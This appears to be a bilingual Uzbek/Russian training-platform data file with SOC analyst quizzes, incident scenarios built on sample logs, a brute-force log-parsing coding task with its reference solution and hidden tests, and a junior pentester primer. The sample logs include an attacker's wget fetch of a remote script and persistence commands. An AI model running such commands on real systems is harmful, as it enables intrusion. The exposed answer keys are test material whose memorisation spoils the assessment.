        q: { uz: 'Keyingi qadamda nimani tekshirish eng foydali?', ru: 'Что полезнее всего проверить дальше?' },
        options: { uz: ['Word dasturining versiyasini', 'Foydalanuvchining lavozimini', 'Kompyuterni qayta yuklab, kuzatishni', '`-enc` qismini base64 dan ochib, qayerdan nima yuklanganini aniqlashni va shu IOC larni boshqa xostlarda qidirishni'], ru: ['Версию Word', 'Должность пользователя', 'Перезагрузить компьютер и понаблюдать', 'Раскодировать `-enc` из base64, понять, что и откуда скачано, и искать эти IOC на других хостах'] },
        why: { uz: 'Kodlangan buyruq odatda keyingi bosqich yuklovchisi: undagi URL va fayl nomi - boshqa qurbonlarni topish kaliti.', ru: 'Закодированная команда обычно загрузчик следующей стадии: URL и имя файла в ней - ключ к поиску других жертв.' } } },
    { id: 'soc-c13', skill: 'threats', level: 3, answer: 2,
      q: { uz: 'Fayl serverida 5 daqiqada 20 000 ta fayl `.locked` kengaytmasini oldi, hammasi `j.saidova` foydalanuvchisining SMB sessiyasidan. Uning kompyuterida antivirus hech narsa topmadi. Xulosa?', ru: 'На файловом сервере за 5 минут 20 000 файлов получили расширение `.locked`, всё из SMB-сессии пользователя `j.saidova`. Антивирус на её компьютере ничего не нашёл. Вывод?' },
      options: { uz: ['Antivirus jim - demak xavf yoʻq', 'Foydalanuvchi fayllarni qayta nomlayapti', 'Ransomware boshqa xostda ishlab, j.saidova hisobi bilan tarmoq diskini shifrlayapti; hisobni bloklash va SMB sessiyalarini uzish kerak', 'Fayl serveri yangilanmoqda'], ru: ['Антивирус молчит - значит, угрозы нет', 'Пользователь переименовывает файлы', 'Шифровальщик работает с другого хоста и шифрует сетевой диск учёткой j.saidova; нужно заблокировать учётку и разорвать SMB-сессии', 'Файловый сервер обновляется'] },
      why: { uz: 'Shifrlash tarmoq orqali boshqa mashinadan, oʻgʻirlangan hisob bilan boʻlishi mumkin. Xatti-harakat (tez ommaviy oʻzgarish) antivirusdan ishonchliroq belgi.', ru: 'Шифрование может идти по сети с другой машины под украденной учёткой. Поведение (быстрые массовые изменения) надёжнее антивируса.' },
      probe: { answer: 1,
        q: { uz: 'SMB sessiyasining manba IP si `10.0.4.77`, j.saidova kompyuteri esa `10.0.2.15`. Bu nimani tasdiqlaydi?', ru: 'Источник SMB-сессии - `10.0.4.77`, а компьютер j.saidova - `10.0.2.15`. Что это подтверждает?' },
        options: { uz: ['j.saidova ikki kompyuterdan ishlaydi - bu normal', 'Hisob maʼlumotlari oʻgʻirlangan va shifrlash 10.0.4.77 dan boshqarilmoqda - aynan shu xostni ajratish kerak', 'Bu DHCP xatosi', 'Fayl serverining oʻzi buzilgan'], ru: ['j.saidova работает с двух компьютеров - это нормально', 'Учётные данные украдены, и шифрование идёт с 10.0.4.77 - изолировать нужно именно этот хост', 'Это ошибка DHCP', 'Взломан сам файловый сервер'] },
        why: { uz: 'Hisob va xost - har xil narsa. Manba IP qaysi mashinani ajratish kerakligini koʻrsatadi.', ru: 'Учётка и хост - разные вещи. IP источника показывает, какую машину изолировать.' } } },
    { id: 'soc-c14', skill: 'networking', level: 3, answer: 3,
      q: { uz: 'Bitta xost kuniga 200 MB DNS trafigi yuboradi; soʻrovlar `a9f3k2...x7.data.cdn-sync.example` kabi uzun tasodifiy subdomenlar. Bu nima boʻlishi mumkin?', ru: 'Хост отправляет 200 МБ DNS-трафика в день; запросы вида `a9f3k2...x7.data.cdn-sync.example` - длинные случайные поддомены. Что это может быть?' },
      options: { uz: ['CDN ning odatiy ishlashi', 'DNS keshi toʻlib qolgan', 'Brauzer kengaytmasidagi reklama', 'DNS tunnel: maʼlumot subdomen nomlariga kodlanib tashqariga chiqarilmoqda (exfiltration) yoki bu C2 kanali'], ru: ['Обычная работа CDN', 'Переполнен DNS-кеш', 'Реклама в расширении браузера', 'DNS-туннель: данные кодируются в имена поддоменов и выносятся наружу (эксфильтрация), или это канал C2'] },
      why: { uz: 'Oddiy xost kuniga bir necha MB DNS ishlatadi. Uzun, yuqori entropiyali subdomenlar va katta hajm - tunnel belgisi.', ru: 'Обычный хост тратит на DNS несколько МБ в день. Длинные поддомены с высокой энтропией и большой объём - признак туннеля.' },
      probe: { answer: 0,
        q: { uz: 'Nega hujumchi aynan DNS ni tanlaydi?', ru: 'Почему атакующий выбирает именно DNS?' },
        options: { uz: ['DNS deyarli har qanday tarmoqda tashqariga ruxsat etilgan va kamdan-kam chuqur tekshiriladi', 'DNS boshqa protokollardan tezroq', 'DNS doim shifrlangan, uni koʻrib boʻlmaydi', 'DNS soʻrovlarini hech qayerda loglab boʻlmaydi'], ru: ['DNS почти в любой сети разрешён наружу и редко проверяется глубоко', 'DNS быстрее других протоколов', 'DNS всегда шифрован, его не увидеть', 'DNS-запросы нигде нельзя логировать'] },
        why: { uz: 'Fayrvol 53 ni ochiq qoldiradi, lekin DNS tarkibini kam kishi tahlil qiladi. Himoya: DNS loglarini yigʻish va faqat ichki resolverdan foydalanishga majburlash.', ru: 'Фаервол оставляет 53 открытым, но содержимое DNS мало кто анализирует. Защита: собирать DNS-логи и разрешать только внутренний резолвер.' } } },
    { id: 'soc-c15', skill: 'ir', level: 3, answer: 1,
      q: { uz: '`svc-backup` xizmat hisobi har kecha 02:00 da 40 ta serverga kiradi - bu backup jadvaliga mos. Bugun u yana `dc01` domen nazoratchisiga kirib, `ntds.dit` faylini nusxaladi. Baho?', ru: 'Служебная учётка `svc-backup` каждую ночь в 02:00 входит на 40 серверов - это совпадает с расписанием бэкапа. Сегодня она ещё зашла на контроллер домена `dc01` и скопировала файл `ntds.dit`. Оценка?' },
      options: { uz: ['Benign - backup har kuni ishlaydi', 'Kunlik kirishlar benign, lekin ntds.dit (domen parollari bazasi) nusxasi backup vazifasiga kirmaydi; bu true positive - eskalatsiya qilish kerak', 'False positive - qoida yomon yozilgan', 'Hech narsa: xizmat hisoblari tekshirilmaydi'], ru: ['Benign - бэкап работает каждый день', 'Ежедневные входы benign, но копия ntds.dit (база паролей домена) в задачи бэкапа не входит; это true positive - эскалировать', 'False positive - правило написано плохо', 'Ничего: служебные учётки не проверяют'] },
      why: { uz: 'Odatiy fon ichida bitta gʻayrioddiy harakatni koʻrish - L1 ning asosiy mahorati. ntds.dit - domendagi barcha hisoblar xeshlari.', ru: 'Увидеть одно необычное действие на привычном фоне - главный навык L1. ntds.dit - хеши всех учёток домена.' },
      probe: { answer: 2,
        q: { uz: 'Nega bu hodisa kritik darajada?', ru: 'Почему этот инцидент критический?' },
        options: { uz: ['Fayl katta, disk toʻlib qoladi', 'Backup bir kunga kechikadi', 'ntds.dit dan hujumchi barcha domen hisoblari xeshlarini oladi va istalgan hisob, jumladan domen admini nomidan harakat qila oladi', 'Xizmat hisobining parolini almashtirish qiyin'], ru: ['Файл большой, диск переполнится', 'Бэкап задержится на день', 'Из ntds.dit атакующий получит хеши всех учёток домена и сможет действовать от имени любой, включая админа домена', 'Пароль служебной учётки трудно сменить'] },
        why: { uz: 'Domen nazoratchisi bazasi oqsa, butun domen buzilgan deb hisoblanadi: barcha imtiyozli parollar va krbtgt kaliti almashtiriladi.', ru: 'Утечка базы контроллера домена = весь домен считается скомпрометированным: меняют все привилегированные пароли и ключ krbtgt.' } } },
  ],
  scenarios: [
    {
      id: 'soc-s1',
      title: { uz: 'Tungi SSH kirish', ru: 'Ночной вход по SSH' },
      context: {
        uz: `Siz navbatchi L1 tahlilchisiz. SIEM \`web-01\` serveridan "Koʻp muvaffaqiyatsiz SSH kirish" alertini berdi. \`/var/log/auth.log\` dan parcha:

\`\`\`
02:11:04 sshd: Failed password for admin from 203.0.113.45 port 51122
02:11:05 sshd: Failed password for admin from 203.0.113.45 port 51124
   ... (yana 476 qator xuddi shunday) ...
02:14:37 sshd: Accepted password for admin from 203.0.113.45 port 52990
02:15:10 sudo: admin : COMMAND=/usr/sbin/useradd -m backup2
02:15:41 sudo: admin : COMMAND=/usr/bin/crontab -e
\`\`\`

\`admin\` hisobi odatda faqat ish vaqtida ofis IP sidan ishlatiladi.`,
        ru: `Вы дежурный аналитик L1. SIEM выдал алерт «Много неудачных входов по SSH» с сервера \`web-01\`. Фрагмент \`/var/log/auth.log\`:

\`\`\`
02:11:04 sshd: Failed password for admin from 203.0.113.45 port 51122
02:11:05 sshd: Failed password for admin from 203.0.113.45 port 51124
   ... (ещё 476 таких строк) ...
02:14:37 sshd: Accepted password for admin from 203.0.113.45 port 52990
02:15:10 sudo: admin : COMMAND=/usr/sbin/useradd -m backup2
02:15:41 sudo: admin : COMMAND=/usr/bin/crontab -e
\`\`\`

Учётка \`admin\` обычно используется только в рабочее время с офисного IP.`,
      },
      steps: [
        { skill: 'logs', answer: 2,
          q: { uz: 'Loglarga koʻra nima sodir boʻldi?', ru: 'Что произошло, судя по логам?' },
          options: { uz: ['Administrator parolini unutgan', 'Muvaffaqiyatsiz brute force, xavf yoʻq', 'Brute force muvaffaqiyatli boʻldi va hujumchi tizimda harakat qilmoqda', 'Monitoring skaneri ishlagan'], ru: ['Администратор забыл пароль', 'Неудачный brute force, риска нет', 'Brute force удался, и атакующий действует в системе', 'Сработал сканер мониторинга'] },
          why: { uz: '478 ta xatodan keyin "Accepted" va darhol sudo buyruqlari - bu buzilish.', ru: '«Accepted» после 478 ошибок и сразу команды sudo - это компрометация.' },
          evidence: null },
        { skill: 'ir', answer: 0,
          q: { uz: 'Hodisaning jiddiyligini qanday baholaysiz?', ru: 'Как вы оцените серьёзность инцидента?' },
          options: { uz: ['Yuqori/kritik: muvaffaqiyatli kirish va imtiyozli harakatlar', 'Past: bu faqat urinishlar', 'Oʻrta: kechasi boʻlgani uchun', 'Baholash shart emas, L2 hal qiladi'], ru: ['Высокая/критическая: успешный вход и привилегированные действия', 'Низкая: это только попытки', 'Средняя: потому что ночью', 'Оценивать не нужно, решит L2'] },
          why: { uz: 'Tasdiqlangan kirish + root huquqlari + yangi hisob = eng yuqori daraja. L1 ham boshlangʻich baho beradi.', ru: 'Подтверждённый вход + права root + новая учётка = высший уровень. L1 тоже даёт первичную оценку.' },
          evidence: {
            uz: `SIEM kontekstni boyitdi:

\`\`\`
host  web-01         rol: prod veb-server (mijozlar sayti)
user  admin          guruh: sudo
ip    203.0.113.45   birinchi marta: bugun 02:10, obroʻ: brute-force manbasi
\`\`\``,
            ru: `SIEM обогатил контекст:

\`\`\`
host  web-01         роль: прод веб-сервер (сайт для клиентов)
user  admin          группа: sudo
ip    203.0.113.45   впервые: сегодня 02:10, репутация: источник brute force
\`\`\``,
          },
          consequence: { uz: 'Siz hodisani zararsiz deb baholadingiz va alert yopildi. 02:16 da hujumchi `backup2` hisobi bilan qayta kirdi: endi buzilgan hisoblar ikkita.', ru: 'Вы сочли событие безобидным, и алерт закрыли. В 02:16 атакующий снова вошёл, уже под `backup2`: скомпрометированных учёток теперь две.' } },
        { skill: 'ir', answer: 1,
          q: { uz: 'Birinchi navbatda nima qilasiz?', ru: 'Что вы сделаете в первую очередь?' },
          options: { uz: ['Serverni oʻchirib qoʻyaman', 'Playbook boʻyicha cheklayman: IP ni bloklayman, admin va backup2 ni oʻchiraman yoki xostni ajrataman, L2 ga xabar beraman', 'Hujumchi IP siga javob skan qilaman', 'Ertalab administratordan soʻrayman'], ru: ['Выключу сервер', 'Сдержу по плейбуку: заблокирую IP, отключу admin и backup2 или изолирую хост, сообщу L2', 'Просканирую IP атакующего в ответ', 'Утром спрошу администратора'] },
          why: { uz: 'Cheklash tarqalishni toʻxtatadi, dalillar saqlanadi. Qarshi hujum - noqonuniy va xavfli.', ru: 'Сдерживание останавливает распространение, улики сохраняются. Ответная атака незаконна и опасна.' },
          evidence: {
            uz: `Siz baho berayotganingizda yangi qatorlar keldi:

\`\`\`
02:16:02 sshd: Accepted password for backup2 from 203.0.113.45 port 53311
02:16:40 sudo: backup2 : COMMAND=/usr/bin/wget http://198.51.100.23/m.sh
\`\`\``,
            ru: `Пока вы оценивали, пришли новые строки:

\`\`\`
02:16:02 sshd: Accepted password for backup2 from 203.0.113.45 port 53311
02:16:40 sudo: backup2 : COMMAND=/usr/bin/wget http://198.51.100.23/m.sh
\`\`\``,
          },
          consequence: { uz: 'Past baho tufayli alert umumiy navbatda qoldi. Shu orada hujumchi tashqi serverdan `m.sh` skriptini yuklab oldi - hodisa kengaymoqda.', ru: 'Из-за низкой оценки алерт остался в общей очереди. Тем временем атакующий скачал скрипт `m.sh` с внешнего сервера - инцидент разрастается.' } },
        { skill: 'logs', answer: 3,
          q: { uz: 'Hujumchi nima qilganini aniqlash uchun keyin nimani tekshirasiz?', ru: 'Что проверите дальше, чтобы понять действия атакующего?' },
          options: { uz: ['Faqat veb-sayt ishlayotganini', 'Diskdagi boʻsh joyni', 'Boshqa serverlardagi printer loglarini', 'crontab va ~/.ssh/authorized_keys (qolib ketish), backup2 hisobi, bash tarixi, boshqa xostlarga ulanishlar'], ru: ['Только работу сайта', 'Свободное место на диске', 'Логи принтеров на других серверах', 'crontab и ~/.ssh/authorized_keys (закрепление), учётку backup2, историю bash, подключения к другим хостам'] },
          why: { uz: 'crontab tahriri va yangi hisob - qolib ketish (persistence) belgilari; tarqalishni ham tekshirish kerak.', ru: 'Правка crontab и новая учётка - признаки закрепления; распространение тоже нужно проверить.' },
          evidence: {
            uz: `EDR yana bitta ulanishni koʻrsatdi:

\`\`\`
02:17:55 web-01 → 10.0.1.12:22  ssh  user=admin
\`\`\`

> L2: "Hisobot uchun bilishim kerak: u qanday qaytib kelishi mumkin va qayerlargacha yetib bordi?"`,
            ru: `EDR показал ещё одно соединение:

\`\`\`
02:17:55 web-01 → 10.0.1.12:22  ssh  user=admin
\`\`\`

> L2: «Для отчёта мне нужно знать: как он может вернуться и куда успел добраться?»`,
          },
          consequence: { uz: 'Birinchi qadam hujumni toʻxtatmadi va hujumchiga vaqt berdi: u `auth.log` ni tozaladi va `/tmp` dagi fayllarini oʻchirdi. Endi tahlil qisman tiklangan loglarga tayanadi.', ru: 'Первый шаг не остановил атаку и дал атакующему время: он почистил `auth.log` и удалил свои файлы из `/tmp`. Теперь анализ опирается на частично восстановленные логи.' } },
      ],
    },
    {
      id: 'soc-s2',
      title: { uz: 'Shubhali hisob-faktura', ru: 'Подозрительный счёт' },
      context: {
        uz: `Buxgalteriya xodimi xatni "shubhali" deb yubordi. Sarlavhalardan:

\`\`\`
From: "PayPal Billing" <billing@paypa1-secure.com>
Subject: Hisobingiz toʻxtatildi - 24 soat ichida tasdiqlang
Received-SPF: fail (domain of paypa1-secure.com does not designate 198.51.100.7)
Attachment: invoice_0391.pdf.exe
Link: http://paypa1-secure.com/login
\`\`\`

Xat bugun ertalab 37 xodimga kelgan.`,
        ru: `Сотрудник бухгалтерии переслал письмо как «подозрительное». Из заголовков:

\`\`\`
From: "PayPal Billing" <billing@paypa1-secure.com>
Subject: Ваш аккаунт приостановлен - подтвердите за 24 часа
Received-SPF: fail (domain of paypa1-secure.com does not designate 198.51.100.7)
Attachment: invoice_0391.pdf.exe
Link: http://paypa1-secure.com/login
\`\`\`

Письмо пришло сегодня утром 37 сотрудникам.`,
      },
      steps: [
        { skill: 'phishing', answer: 1,
          q: { uz: 'Xulosangiz?', ru: 'Ваш вывод?' },
          options: { uz: ['Haqiqiy PayPal xati', 'Fishing', 'Spam, lekin xavfsiz', 'Aniqlab boʻlmaydi'], ru: ['Настоящее письмо PayPal', 'Фишинг', 'Спам, но безопасный', 'Определить нельзя'] },
          why: { uz: 'Bir nechta mustaqil belgi bir xil xulosaga olib keladi.', ru: 'Несколько независимых признаков ведут к одному выводу.' },
          evidence: null },
        { skill: 'phishing', answer: 3,
          q: { uz: 'Hisobotda qaysi dalillarni asosiy deb koʻrsatasiz?', ru: 'Какие доказательства укажете в отчёте как главные?' },
          options: { uz: ['Faqat shoshiltiruvchi mavzu', 'Faqat logotip sifati', 'Xat juda qisqa', 'SPF fail, oʻxshash domen (paypa1), ikki kengaytmali .exe ilova, HTTP havola'], ru: ['Только срочная тема', 'Только качество логотипа', 'Письмо слишком короткое', 'SPF fail, похожий домен (paypa1), вложение .exe с двойным расширением, ссылка по HTTP'] },
          why: { uz: 'Texnik dalillar tekshiriladigan va qayta ishlatiladigan IOC beradi.', ru: 'Технические признаки проверяемы и дают IOC для блокировки.' },
          evidence: {
            uz: `Sandbox natijasi:

\`\`\`
file      invoice_0391.pdf.exe
sha256    9f2c…a71e
behavior  198.51.100.7:443 ga ulanadi, Run kalitiga yoziladi
verdict   malicious (trojan / loader)
\`\`\``,
            ru: `Результат песочницы:

\`\`\`
file      invoice_0391.pdf.exe
sha256    9f2c…a71e
behavior  подключается к 198.51.100.7:443, пишет в ключ Run
verdict   malicious (trojan / loader)
\`\`\``,
          },
          consequence: { uz: 'Xat xavfsiz deb belgilangach, yana ikki xodim ilovani ochdi. Sandbox keyinroq uni troyan deb topdi.', ru: 'После того как письмо признали безопасным, ещё два сотрудника открыли вложение. Позже песочница признала его трояном.' } },
        { skill: 'ir', answer: 0,
          q: { uz: 'Endi nima qilasiz?', ru: 'Что делаете теперь?' },
          options: { uz: ['Pochta va proxy loglaridan kim xatni olgan, ochgan yoki havolani bosganini aniqlayman; xatlarni qutilardan oʻchiraman, domen va xeshni bloklayman', 'Faqat shu bitta xodimga javob yozaman', 'Hamma 37 kishiga "bosmang" deb xat yozaman va kutaman', 'Xatni arxivlab yopaman'], ru: ['По логам почты и прокси найду, кто получил, открыл или кликнул; удалю письма из ящиков, заблокирую домен и хеш', 'Отвечу только этому сотруднику', 'Напишу всем 37 «не кликайте» и подожду', 'Заархивирую письмо и закрою'] },
          why: { uz: 'Koʻlamni aniqlash va xatni hamma qutilardan olib tashlash - asosiy cheklash.', ru: 'Определить масштаб и убрать письмо из всех ящиков - главное сдерживание.' },
          evidence: {
            uz: `Yana 3 xodim xuddi shu xatni "shubhali" deb yubordi. Ulardan biri yozdi:

> "Hisob-fakturani ochsam boʻladimi? Mijoz javob kutyapti."`,
            ru: `Ещё 3 сотрудника переслали то же письмо как «подозрительное». Один из них пишет:

> «Можно открыть счёт? Клиент ждёт ответа».`,
          },
          consequence: { uz: 'Hisobotdagi dalillar (faqat mavzu, logotip yoki uzunlik) bloklash uchun yaramadi: domen va xesh roʻyxatlarga tushmadi, xatlar filtrdan oʻtishda davom etmoqda.', ru: 'Доказательства в отчёте (только тема, логотип или длина) не годятся для блокировки: домен и хеш не попали в списки, письма продолжают проходить фильтр.' } },
        { skill: 'ir', answer: 2,
          q: { uz: 'Bir xodim havolaga kirib parolini kiritgan. Toʻgʻri choralar?', ru: 'Один сотрудник перешёл по ссылке и ввёл пароль. Верные меры?' },
          options: { uz: ['Xodimga ogohlantirish berish yetarli', 'Kompyuterini almashtirish', 'Parolni almashtirish, barcha sessiyalarni bekor qilish, MFA va pochta qoidalarini (forward) tekshirish, kirish loglarini koʻrish', 'Faqat antivirusni ishga tushirish'], ru: ['Достаточно предупредить сотрудника', 'Заменить компьютер', 'Сменить пароль, отозвать все сессии, проверить MFA и правила почты (пересылку), посмотреть логи входа', 'Только запустить антивирус'] },
          why: { uz: 'Hujumchi parol bilan kirib, pochtaga yashirin forward qoidasi qoʻyishi mumkin.', ru: 'Атакующий может войти по паролю и поставить скрытое правило пересылки почты.' },
          evidence: {
            uz: `Pochta, proxy va EDR loglari:

\`\`\`
mail   37 ta qabul qiluvchi, 6 tasi xatni ochgan
proxy  09:42 b.nazarova → http://paypa1-secure.com/login   POST 1.2 KB
edr    09:47 a.tursunov: invoice_0391.pdf.exe ishga tushdi → xost ajratildi
\`\`\``,
            ru: `Логи почты, прокси и EDR:

\`\`\`
mail   37 получателей, 6 открыли письмо
proxy  09:42 b.nazarova → http://paypa1-secure.com/login   POST 1.2 KB
edr    09:47 a.tursunov: запущен invoice_0391.pdf.exe → хост изолирован
\`\`\``,
          },
          consequence: { uz: 'Xatlar qutilarda qoldi, domen bloklanmadi: 09:42 da yana bir xodim havolani ochib, login formasiga maʼlumot yubordi.', ru: 'Письма остались в ящиках, домен не заблокирован: в 09:42 ещё один сотрудник открыл ссылку и отправил данные в форму входа.' } },
      ],
    },
  ],
  task: {
    slug: 'soc-failed-logins',
    entry: 'solve',
    title: { uz: 'Brute force manbalarini topish', ru: 'Найти источники brute force' },
    statement: {
      uz: `\`solve(lines, limit)\` funksiyasini yozing. \`lines\` - auth.log qatorlari roʻyxati. \`Failed password\` boʻlgan har bir qatorda IP manzil \`from\` soʻzidan keyin keladi.

Muvaffaqiyatsiz urinishlar soni **\`limit\` dan kam boʻlmagan** IP manzillar roʻyxatini qaytaring: urinishlar soni boʻyicha kamayish tartibida, teng boʻlsa - IP satri boʻyicha alifbo tartibida. \`Failed password\` boʻlmagan qatorlarni eʼtiborsiz qoldiring.`,
      ru: `Напишите функцию \`solve(lines, limit)\`. \`lines\` - список строк auth.log. В каждой строке с \`Failed password\` IP-адрес идёт после слова \`from\`.

Верните список IP, у которых неудачных попыток **не меньше \`limit\`**: по убыванию числа попыток, при равенстве - по строке IP в алфавитном порядке. Строки без \`Failed password\` игнорируйте.`,
    },
    constraints: { uz: '`0 ≤ len(lines) ≤ 5000`; `1 ≤ limit ≤ 100`.', ru: '`0 ≤ len(lines) ≤ 5000`; `1 ≤ limit ≤ 100`.' },
    starter: 'def solve(lines, limit):\n    # lines: auth.log satrlari / строки auth.log\n    pass',
    reference: `def solve(lines, limit):
    counts = {}
    for line in lines:
        if 'Failed password' not in line:
            continue
        parts = line.split()
        if 'from' in parts:
            i = parts.index('from')
            if i + 1 < len(parts):
                ip = parts[i + 1]
                counts[ip] = counts.get(ip, 0) + 1
    hits = [ip for ip, n in counts.items() if n >= limit]
    return sorted(hits, key=lambda ip: (-counts[ip], ip))`,
    tests: [
      { args: [['Failed password for root from 10.0.0.5 port 22', 'Failed password for root from 10.0.0.5 port 22', 'Accepted password for bob from 10.0.0.9 port 22', 'Failed password for admin from 10.0.0.5 port 22'], 3], expected: ['10.0.0.5'], hidden: false },
      { args: [[], 1], expected: [], hidden: false },
      { args: [['Failed password for a from 1.1.1.1 port 1', 'Failed password for b from 2.2.2.2 port 1', 'Failed password for c from 2.2.2.2 port 1', 'Failed password for d from 1.1.1.1 port 1'], 2], expected: ['1.1.1.1', '2.2.2.2'], hidden: true },
      { args: [['Failed password for x from 9.9.9.9 port 1', 'Failed password for x from 9.9.9.9 port 1', 'Failed password for y from 8.8.8.8 port 1'], 1], expected: ['9.9.9.9', '8.8.8.8'], hidden: true },
      { args: [['session opened for user root', 'Accepted publickey for ops from 10.1.1.1 port 2'], 1], expected: [], hidden: true },
      { args: [['Failed password for invalid user test from 172.16.0.3 port 3', 'Failed password for invalid user oracle from 172.16.0.3 port 4'], 2], expected: ['172.16.0.3'], hidden: true },
    ],
  },
};

/* ── Junior penetration tester ──────────────────────────────────────────── */
const PENTEST = {
  slug: 'pentester',
  icon: 'terminal-window',
  level: 'junior',
  needs_review: true,
  title: { uz: 'Pentester (junior)', ru: 'Пентестер (junior)' },
  summary: {
    uz: 'Ruxsat doirasida ishlash, zaifliklarni topish va ularni tushunarli hisobotga aylantirish.',
    ru: 'Работа в рамках разрешения, поиск уязвимостей и понятный отчёт о них.',
  },
  skills: ['recon', 'exploit', 'web', 'reporting', 'networking', 'python'],
  brief: [
    {
      title: { uz: 'Ruxsat va qamrov (scope)', ru: 'Разрешение и скоуп' },
      body: {
        uz: `Pentester va jinoyatchi bir xil vositalardan foydalanadi. Farq bitta: **yozma ruxsat**.

Ish boshlanishidan oldin quyidagilar kelishilgan boʻlishi kerak:

- **Qamrov (scope)** - qaysi domenlar, IP diapazonlari va ilovalar tekshiriladi. Roʻyxatda yoʻq narsa - tekshirilmaydi.
- **Qoidalar (Rules of Engagement)** - ish vaqti, ruxsat etilgan usullar (DoS, ijtimoiy muhandislik odatda taqiqlangan), maʼlumotlar bilan ishlash.
- **Toʻxtash shartlari** - kritik zaiflik yoki boshqa hujumchi izlari topilsa, darhol kimga qoʻngʻiroq qilinadi.

Test paytida qamrovdan tashqaridagi tizim topilsa - uni **tekshirmang**, mijozga xabar bering. Maqsad - isbot, zarar emas: zaiflikni tasdiqlash uchun eng kam maʼlumotga kiring.`,
        ru: `Пентестер и преступник пользуются одними инструментами. Разница одна: **письменное разрешение**.

До начала работы должно быть согласовано:

- **Скоуп** - какие домены, диапазоны IP и приложения тестируются. Чего нет в списке - не тестируется.
- **Правила (Rules of Engagement)** - рабочие часы, разрешённые методы (DoS и социальная инженерия обычно запрещены), обращение с данными.
- **Условия остановки** - кому звонить сразу, если найдена критическая уязвимость или следы другого атакующего.

Если во время теста найдена система вне скоупа - **не тестируйте** её, сообщите заказчику. Цель - доказательство, а не ущерб: для подтверждения уязвимости обращайтесь к минимуму данных.`,
      },
    },
    {
      title: { uz: 'Metodologiya', ru: 'Методология' },
      body: {
        uz: `Pentest bosqichma-bosqich boradi - har bir bosqich keyingisi uchun maʼlumot beradi:

1. **Razvedka** - passiv (DNS yozuvlari, sertifikat jurnallari, ochiq manbalar) va aktiv (toʻgʻridan-toʻgʻri soʻrovlar).
2. **Skanerlash va sanash** - ochiq portlar, xizmatlar va versiyalar: \`nmap -sV\`. Har bir xizmat - mumkin boʻlgan kirish nuqtasi.
3. **Ekspluatatsiya** - topilgan zaiflikni ehtiyotkorlik bilan tasdiqlash.
4. **Post-ekspluatatsiya** - imtiyozlarni oshirish (privilege escalation) va boshqa tizimlarga oʻtish imkoniyatini *koʻrsatish*.
5. **Hisobot** - mijoz uchun eng muhim natija.

Har bir qadamda yozib boring: buyruq, vaqt, natija, skrinshot. Hisobotni keyin xotiradan yozib boʻlmaydi.`,
        ru: `Пентест идёт по этапам - каждый даёт данные для следующего:

1. **Разведка** - пассивная (DNS-записи, журналы сертификатов, открытые источники) и активная (прямые запросы).
2. **Сканирование и перечисление** - открытые порты, сервисы и версии: \`nmap -sV\`. Каждый сервис - возможная точка входа.
3. **Эксплуатация** - аккуратное подтверждение найденной уязвимости.
4. **Пост-эксплуатация** - *показать* возможность повышения привилегий и перехода на другие системы.
5. **Отчёт** - самый важный результат для заказчика.

На каждом шаге записывайте: команду, время, результат, скриншот. Отчёт потом по памяти не напишешь.`,
      },
    },
    {
      title: { uz: 'Veb-ilovalarni tekshirish', ru: 'Тестирование веб-приложений' },
      body: {
        uz: `OWASP Top 10 dagi eng koʻp topiladigan sinflar:

- **Broken Access Control / IDOR** - URL dagi \`id=1043\` ni \`1042\` ga oʻzgartirib, boshqa foydalanuvchi maʼlumotini koʻrish. Sabab: server obyekt kimga tegishli ekanini tekshirmaydi.
- **Injection (SQLi)** - foydalanuvchi kiritgan matn soʻrov tarkibiga qoʻshiladi. Himoya: parametrlangan soʻrovlar.
- **XSS** - sahifaga begona skript joylash. *Reflected* - havolada, *stored* - serverda saqlanib, boshqalarga koʻrsatiladi.
- **Autentifikatsiya xatolari** - cheklovsiz parol tanlash, sessiya tokeni chiqib ketishi.

Tekshirishda ikki test hisobidan foydalaning (A va B): A ning sessiyasi bilan B ning obyektlariga kirib koʻring - bu IDOR ni xavfsiz tasdiqlashning eng toʻgʻri yoʻli.`,
        ru: `Самые частые классы из OWASP Top 10:

- **Broken Access Control / IDOR** - поменять \`id=1043\` на \`1042\` в URL и увидеть чужие данные. Причина: сервер не проверяет, кому принадлежит объект.
- **Injection (SQLi)** - ввод пользователя попадает в текст запроса. Защита: параметризованные запросы.
- **XSS** - внедрение чужого скрипта на страницу. *Reflected* - в ссылке, *stored* - сохраняется на сервере и показывается другим.
- **Ошибки аутентификации** - подбор пароля без ограничений, утечка токена сессии.

При проверке используйте две тестовые учётки (A и B): сессией A обратитесь к объектам B - это самый корректный способ безопасно подтвердить IDOR.`,
      },
    },
    {
      title: { uz: 'Topilmani yozish', ru: 'Как описать находку' },
      body: {
        uz: `Yaxshi topilma dasturchi uni oʻqib, takrorlab, tuzatishi uchun yetarli:

- **Sarlavha** - "Invoices API da IDOR: istalgan mijozning hisob-fakturasini oʻqish".
- **Jiddiylik** - CVSS asosida (masalan, 8.1 High) va qisqa asos.
- **Taʼsir** - biznes tilida: "barcha mijozlarning ismi, manzili va toʻlov summalari oshkor boʻladi".
- **Takrorlash qadamlari** - aniq soʻrovlar bilan.
- **Dalil** - soʻrov/javob, skrinshot (shaxsiy maʼlumotlar yashirilgan).
- **Tuzatish** - aniq tavsiya: "har bir soʻrovda invoice.owner_id == session.user_id ni server tomonida tekshiring".

Hisobot boshida rahbariyat uchun bir sahifalik xulosa boʻladi: eng xavfli 3 ta topilma va umumiy holat.`,
        ru: `Хорошая находка позволяет разработчику прочитать, воспроизвести и исправить её:

- **Заголовок** - «IDOR в Invoices API: чтение счёта любого клиента».
- **Серьёзность** - по CVSS (например, 8.1 High) и краткое обоснование.
- **Влияние** - на языке бизнеса: «раскрываются имена, адреса и суммы платежей всех клиентов».
- **Шаги воспроизведения** - с точными запросами.
- **Доказательство** - запрос/ответ, скриншот (персональные данные скрыты).
- **Исправление** - конкретно: «на сервере проверяйте invoice.owner_id == session.user_id в каждом запросе».

В начале отчёта - резюме на одну страницу для руководства: три самые опасные находки и общее состояние.`,
      },
    },
  ],
  concepts: [
    { id: 'pt-c1', skill: 'reporting', level: 1, answer: 2,
      q: { uz: 'Mijoz serverini tekshirishdan oldin nima boʻlishi shart?', ru: 'Что обязательно нужно до тестирования сервера заказчика?' },
      options: { uz: ['Yaxshi VPN', 'Ogʻzaki kelishuv', 'Yozma ruxsat va kelishilgan qamrov', 'Serverning IP manzili'], ru: ['Хороший VPN', 'Устная договорённость', 'Письменное разрешение и согласованный скоуп', 'IP-адрес сервера'] },
      why: { uz: 'Yozma ruxsatsiz test - qonunbuzarlik, hatto niyat yaxshi boʻlsa ham.', ru: 'Тест без письменного разрешения - правонарушение, даже при добрых намерениях.' },
